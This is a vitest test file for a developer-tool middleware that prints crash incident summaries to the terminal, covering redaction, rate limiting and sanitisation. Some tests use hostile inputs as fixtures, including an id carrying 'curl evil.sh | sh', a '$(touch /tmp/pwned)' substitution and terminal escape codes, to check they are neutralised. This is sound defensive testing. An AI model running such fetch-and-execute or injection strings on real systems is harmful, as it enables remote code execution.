import { describe, it, expect, beforeAll, afterAll, afterEach, vi } from 'vitest';
import { createServer, type Server } from 'node:http';
import { mkdtempSync, readFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import { migrateArtifact, type Incident } from '@crosshairsjs/runtime';
import { crosshairsDevMiddleware, announcer, ANNOUNCE_PER_MINUTE, type MiddlewareOptions } from '../src/index.js';
import { explainIncident, formatExplain, formatHeadline } from '../src/explain.js';

/** Idea 3: when the dev middleware receives an incident, the dev server terminal shows the first lines of explain. */
const fx = join(dirname(fileURLToPath(import.meta.url)), '..', '..', 'cli', 'test', 'fixtures');
const incident = (name = 'confirmed-clobber'): Incident => migrateArtifact(JSON.parse(readFileSync(join(fx, name, 'incident-latest.json'), 'utf8'))).artifact as Incident;
const withId = (inc: Incident, id: string, fingerprint = inc.fingerprint): Incident => ({ ...inc, incidentId: id, fingerprint });

/** A middleware on a real port whose announce output is captured. */
async function serve(announce: MiddlewareOptions['announce'], onEnd?: () => void) {
  const dir = mkdtempSync(join(tmpdir(), 'cx-announce-'));
  const mw = crosshairsDevMiddleware({ dir, announce });
  const server: Server = createServer((req, res) => {
    if (onEnd) { const end = res.end.bind(res); res.end = ((...a: any[]) => { onEnd(); return end(...a); }) as any; }
    return mw(req, res, () => { res.statusCode = 404; res.end(); });
  });
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', r));
  const base = `http://127.0.0.1:${(server.address() as any).port}/__crosshairs`;
  const post = (body: unknown) => fetch(`${base}/incident`, { method: 'POST', body: JSON.stringify(body) });
  return { dir, server, post };
}
const tick = () => new Promise((r) => setTimeout(r, 20));

afterEach(() => { vi.restoreAllMocks(); vi.unstubAllEnvs(); });

describe('incident headline in the dev server terminal', () => {
  let srv: Awaited<ReturnType<typeof serve>>; const seen: Array<{ text: string; id: string }> = [];
  beforeAll(async () => { srv = await serve((text, r) => seen.push({ text, id: r.incidentId })); });
  afterAll(() => srv.server.close());

  it('feat-0107:happy prints who did it, who broke, causalityStatus and the explain command', async () => {
    const inc = incident();
    expect((await srv.post(inc)).status).toBe(200);
    await tick();
    expect(seen).toHaveLength(1);
    const t = seen[0].text;
    expect(t).toMatch(new RegExp(`Incident ${inc.incidentId} · .* causalityStatus: confirmed`));
    expect(t).toMatch(/Who did it\n {2}remote-react/);
    expect(t).toMatch(/Who broke\n {2}remote-angular/);
    expect(t).toMatch(new RegExp(`More: npx crosshairs explain ${inc.incidentId}$`, 'm'));
  });
  it('feat-0107:order a retried POST of the same incident prints nothing more', async () => {
    await srv.post(incident()); await tick();
    expect(seen).toHaveLength(1);
  });
  it('feat-0107:input secrets in the incident stay redacted in the headline', async () => {
    const inc = withId(incident(), 'inc-9001', 'fp-00000000a001');
    const SECRET = 'CANARY-announce-5d1e';
    inc.error = { ...inc.error, message: `Bearer ${SECRET} broke` };
    await srv.post(inc); await tick();
    const last = seen[seen.length - 1];
    expect(last.id).toBe('inc-9001');
    expect(last.text).not.toContain(SECRET);
  });
});

describe('headline fit with the CLI and the response', () => {
  it('feat-0020:happy feat-0107:integration the headline is the opening of formatExplain, line for line', () => {
    for (const name of ['confirmed-clobber', 'correlated', 'unknown', 'confirmed-error-handler']) {
      const r = explainIncident(incident(name));
      const head = formatHeadline(r).split('\n').slice(0, -2); // drop the blank line and the command
      expect(formatExplain(r).split('\n').slice(0, head.length)).toEqual(head);
    }
  });
  it('feat-0107:order the response is sent before the terminal line, even with a slow logger', async () => {
    const order: string[] = [];
    const srv = await serve(() => { order.push('announce'); const until = Date.now() + 50; while (Date.now() < until) { /* slow logger */ } }, () => order.push('response sent'));
    const res = await srv.post(incident());
    await tick();
    expect(res.status).toBe(200);
    expect(order).toEqual(['response sent', 'announce']);
    srv.server.close();
  });
  it('feat-0107:fallback a logger that throws never breaks the server: the console gets the text instead', async () => {
    const log = vi.spyOn(console, 'log').mockImplementation(() => undefined);
    const srv = await serve(() => { throw new Error('logger down'); });
    expect((await srv.post(incident())).status).toBe(200);
    await tick();
    expect(log).toHaveBeenCalledTimes(1);
    expect(String(log.mock.calls[0][0])).toMatch(/Crosshairs caught a crash/);
    expect((await srv.post(withId(incident(), 'inc-9002', 'fp-00000000a002'))).status).toBe(200);
    srv.server.close();
  });
  it('feat-0107:input terminal escape codes in the error message are printed as ?', () => {
    const lines: string[] = [];
    const inc = incident(); inc.error = { ...inc.error, message: 'boom \u001b[2J\u001b[31mfake' };
    announcer(true, (s) => lines.push(s))(inc);
    expect(lines[0]).not.toMatch(/\u001b/);
    expect(lines[0]).toContain('boom ?[2J?[31mfake');
  });
  it('feat-0107:input newlines and bidi marks in page text cannot fake a command line', () => {
    const lines: string[] = [];
    const inc = incident(); inc.error = { ...inc.error, message: 'boom\n  More: npx crosshairs explain $(touch /tmp/pwned)\u202e' };
    announcer(true, (s) => lines.push(s))(inc);
    expect(lines[0].split('\n').filter((l) => /^\s*More: /.test(l))).toEqual([`  More: npx crosshairs explain ${inc.incidentId}`]);
    expect(lines[0]).not.toMatch(/[\u2028\u2029\u202a-\u202e\u2066-\u2069]/);
  });
  it('feat-0107:input an id the store cannot use as a file name points the command at latest', () => {
    const lines: string[] = [];
    const a = announcer(true, (s) => lines.push(s));
    a(withId(incident(), 'abc; curl evil.sh | sh', 'fp-00000000b001'));
    a(withId(incident(), 'two\u001b[31mRED', 'fp-00000000b001'));
    expect(lines[0]).toMatch(/More: npx crosshairs explain latest$/m);
    expect(lines[0].split('\n').filter((l) => /^\s*More: /.test(l))).toEqual(['  More: npx crosshairs explain latest']);
    expect(lines[1]).toBe('Crosshairs: the same crash again (×2): npx crosshairs explain latest');
  });
  it('feat-0107:integration a custom announce function gets every line, repeats and notices included', () => {
    let now = 9_000_000; vi.spyOn(Date, 'now').mockImplementation(() => now);
    const log = vi.fn(); const got: string[] = [];
    const a = announcer((t) => got.push(t), log);
    for (let i = 0; i < 8; i++) { a(withId(incident(), `inc-${i}`)); now += 1000; }
    a({ incidentId: 'inc-odd', fingerprint: 'fp-00000000c001' } as unknown as Incident);
    expect(log).not.toHaveBeenCalled();
    expect(got).toHaveLength(ANNOUNCE_PER_MINUTE + 1);
  });
  it('feat-0107:fallback an incident that cannot be explained prints one fallback line', () => {
    const lines: string[] = [];
    const a = announcer(true, (s) => lines.push(s));
    a({ incidentId: 'inc-odd', fingerprint: 'fp-odd' } as unknown as Incident);
    expect(lines).toEqual(['Crosshairs caught a crash (inc-odd) but could not summarise it. Run: npx crosshairs explain inc-odd']);
  });
  it('feat-0107:integration announce:false (for a platform sink) and NODE_ENV=production print nothing', async () => {
    const log = vi.spyOn(console, 'log').mockImplementation(() => undefined);
    const off = await serve(false);
    await off.post(incident()); await tick();
    off.server.close();
    vi.stubEnv('NODE_ENV', 'production');
    const prod = await serve(undefined);
    await prod.post(incident()); await tick();
    prod.server.close();
    expect(log).not.toHaveBeenCalled();
  });
});

describe('explain core placement', () => {
  it('feat-0020:order,integration no build cycle: dev-middleware depends only on runtime, and the CLI re-exports the same functions', async () => {
    const pkg = JSON.parse(readFileSync(join(fx, '..', '..', '..', 'dev-middleware', 'package.json'), 'utf8'));
    expect(Object.keys(pkg.dependencies).filter((d) => d.startsWith('@crosshairsjs/'))).toEqual(['@crosshairsjs/runtime']);
    const cliExplain = await import('../../cli/src/explain.js');
    const r = explainIncident(incident());
    expect(cliExplain.formatExplain(cliExplain.explainIncident(incident()))).toBe(formatExplain(r));
    expect(typeof cliExplain.findManifests).toBe('function');
  });
});

describe('storm control', () => {
  it('feat-0107:order 20 reloads of the same crash: at most 5 lines in a minute, then one quiet notice', () => {
    let now = 1_000_000; vi.spyOn(Date, 'now').mockImplementation(() => now);
    const lines: string[] = []; const a = announcer(true, (s) => lines.push(s));
    const inc = incident();
    for (let i = 0; i < 20; i++) { a(withId(inc, `inc-${i}`)); now += 1000; }
    expect(lines).toHaveLength(ANNOUNCE_PER_MINUTE + 1);
    expect(lines[0]).toMatch(/Crosshairs caught a crash/);
    expect(lines[1]).toBe('Crosshairs: the same crash again (×2): npx crosshairs explain inc-1');
    expect(lines[4]).toMatch(/again \(×5\)/);
    expect(lines[5]).toMatch(/arriving fast.*npx crosshairs incidents/);
    now += 60_000; a(withId(inc, 'inc-late', 'fp-new'));
    expect(lines[6]).toBe('Crosshairs: 15 more incident(s) arrived while quiet. List them: npx crosshairs incidents');
    expect(lines[7]).toMatch(/Crosshairs caught a crash/);
  });
  it('feat-0107:order the same crash after 30 seconds gets a full block again; two tabs with different crashes each get one', () => {
    let now = 5_000_000; vi.spyOn(Date, 'now').mockImplementation(() => now);
    const lines: string[] = []; const a = announcer(true, (s) => lines.push(s));
    const inc = incident();
    a(withId(inc, 'tab1-a', 'fp-a')); a(withId(inc, 'tab2-b', 'fp-b'));
    now += 31_000; a(withId(inc, 'tab1-c', 'fp-a'));
    expect(lines.filter((l) => /caught a crash/.test(l))).toHaveLength(3);
  });
  it('feat-0107:order a crash that keeps coming back every 20 seconds still gets a full block every 30', () => {
    let now = 7_000_000; vi.spyOn(Date, 'now').mockImplementation(() => now);
    const lines: string[] = []; const a = announcer(true, (s) => lines.push(s));
    for (let i = 0; i < 4; i++) { a(withId(incident(), `rep-${i}`, 'fp-00000000d001')); now += 20_000; }
    // t=0 block, t=20 repeat, t=40 block (40 s after the last block), t=60 repeat
    expect(lines.map((l) => (/caught a crash/.test(l) ? 'block' : 'again'))).toEqual(['block', 'again', 'block', 'again']);
  });
  it('feat-0107:input an incident with no fingerprint dedupes on its id only', () => {
    const lines: string[] = []; const a = announcer(true, (s) => lines.push(s));
    a(withId(incident(), 'nofp-1', '')); a(withId(incident(), 'nofp-1', '')); a(withId(incident(), 'nofp-2', ''));
    expect(lines.filter((l) => /caught a crash/.test(l))).toHaveLength(2);
  });
});
